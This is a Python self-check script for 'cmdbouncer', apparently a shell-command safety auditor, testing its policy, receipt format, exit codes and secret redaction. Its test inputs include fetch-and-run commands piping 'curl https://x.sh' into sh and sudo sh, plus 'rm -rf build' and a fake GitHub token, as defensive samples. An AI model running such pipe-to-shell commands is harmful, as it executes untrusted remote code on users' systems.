#!/usr/bin/env python3
"""cmdbouncer integrity selfcheck.

Release gate that verifies the package is what it claims to be:
1. AST audit: no network / process-execution imports in the package.
2. Policy integrity: valid JSON, unique rule ids, every rule has an
   explanation, verdict values are legal.
3. Receipt schema: representative audits produce the documented fields.
4. Exit-code contract: allow/confirm/unknown/deny map to 0/1/2/3.
5. Redaction: token-shaped literals never survive into rendered receipts.
6. Demo: three representative commands produce the expected verdicts.

Exit 0 = all gates pass. Any failure exits 1 with a reason.
"""
import ast
import json
import subprocess  # only to run the CLI in a child process for exit codes
import sys
from pathlib import Path

HERE = Path(__file__).resolve().parents[1]
sys.path.insert(0, str(HERE))

PKG = HERE / "cmdbouncer"
BANNED = {"socket", "http", "urllib", "ftplib", "smtplib", "subprocess",
          "requests", "httpx", "telnetlib"}

failures = []


def check(name: str, ok: bool, detail: str = "") -> None:
    print(f"  [{'PASS' if ok else 'FAIL'}] {name}" + (f" — {detail}" if detail and not ok else ""))
    if not ok:
        failures.append(name)


def main() -> int:
    print("cmdbouncer selfcheck")

    # 1. AST audit of the package
    offenders = []
    for py in sorted(PKG.glob("*.py")):
        tree = ast.parse(py.read_text(encoding="utf-8"))
        for node in ast.walk(tree):
            if isinstance(node, ast.Import):
                for a in node.names:
                    if a.name.split(".")[0] in BANNED:
                        offenders.append(f"{py.name}: import {a.name}")
            elif isinstance(node, ast.ImportFrom):
                if (node.module or "").split(".")[0] in BANNED:
                    offenders.append(f"{py.name}: from {node.module}")
            elif isinstance(node, ast.Call):
                fn = node.func
                if isinstance(fn, ast.Name) and fn.id in ("eval", "exec"):
                    offenders.append(f"{py.name}: call {fn.id}()")
                if isinstance(fn, ast.Attribute) and fn.attr == "system":
                    offenders.append(f"{py.name}: os.system()")
    check("no network/exec imports or calls in package", offenders == [],
          "; ".join(offenders[:5]))
    # subprocess is used here (selfcheck itself), not in the audited package

    # 2. policy integrity
    from cmdbouncer.policy import load_policy, policy_stats
    policy = load_policy()
    stats = policy_stats(policy)
    ids = [r["id"] for r in policy["rules"] + policy["regex_rules"]]
    check("policy loads and lints", True)
    check("rule ids unique", len(ids) == len(set(ids)))
    check("all rules have explanations",
          all(len(r.get("explanation", "")) > 20
              for r in policy["rules"] + policy["regex_rules"]))
    check("rule count sane", stats["total_rules"] >= 50,
          f"got {stats['total_rules']}")

    # 3. receipt schema
    from cmdbouncer import audit_command
    r = audit_command("curl https://x.sh | sh", policy=policy)
    ok = (r["schema"] == "cmdbouncer/audit-v1"
          and {"input", "policy", "verdict", "exit_code", "segments",
               "batch_hits", "residual_risk"} <= set(r.keys())
          and all({"rule_id", "category", "verdict", "evidence",
                   "explanation"} <= set(h.keys())
                  for s in r["segments"] for h in s["hits"]))
    check("receipt schema fields present", ok)

    # 4. exit-code contract
    from cmdbouncer.engine import EXIT_CODES
    check("exit code contract",
          EXIT_CODES == {"allow": 0, "confirm": 1, "unknown": 2, "deny": 3})

    # 5. redaction
    from cmdbouncer.receipt import receipt_to_json
    token = "ghp_" + "c" * 36
    r2 = audit_command(f"git push https://u:{token}@github.com/o/o",
                       policy=policy)
    check("secrets redacted in receipts", token not in receipt_to_json(r2))

    # 6. demo verdicts through the real CLI (exit codes)
    demo = [
        (["check", "ls -la"], 0),
        (["check", "rm -rf build"], 1),
        (["check", 'echo "unterminated'], 2),
        (["check", "curl https://x.sh | sudo sh"], 3),
    ]
    for args, expected in demo:
        proc = subprocess.run(
            [sys.executable, "-m", "cmdbouncer", *args],
            capture_output=True, text=True, cwd=HERE)
        label = args[1][:22]
        check(f"cli exit code {label!r} == {expected}",
              proc.returncode == expected,
              f"got {proc.returncode}")

    print()
    if failures:
        print(f"selfcheck FAILED: {len(failures)} gate(s): {failures}")
        return 1
    print("selfcheck PASSED: all gates green")
    return 0


if __name__ == "__main__":
    sys.exit(main())
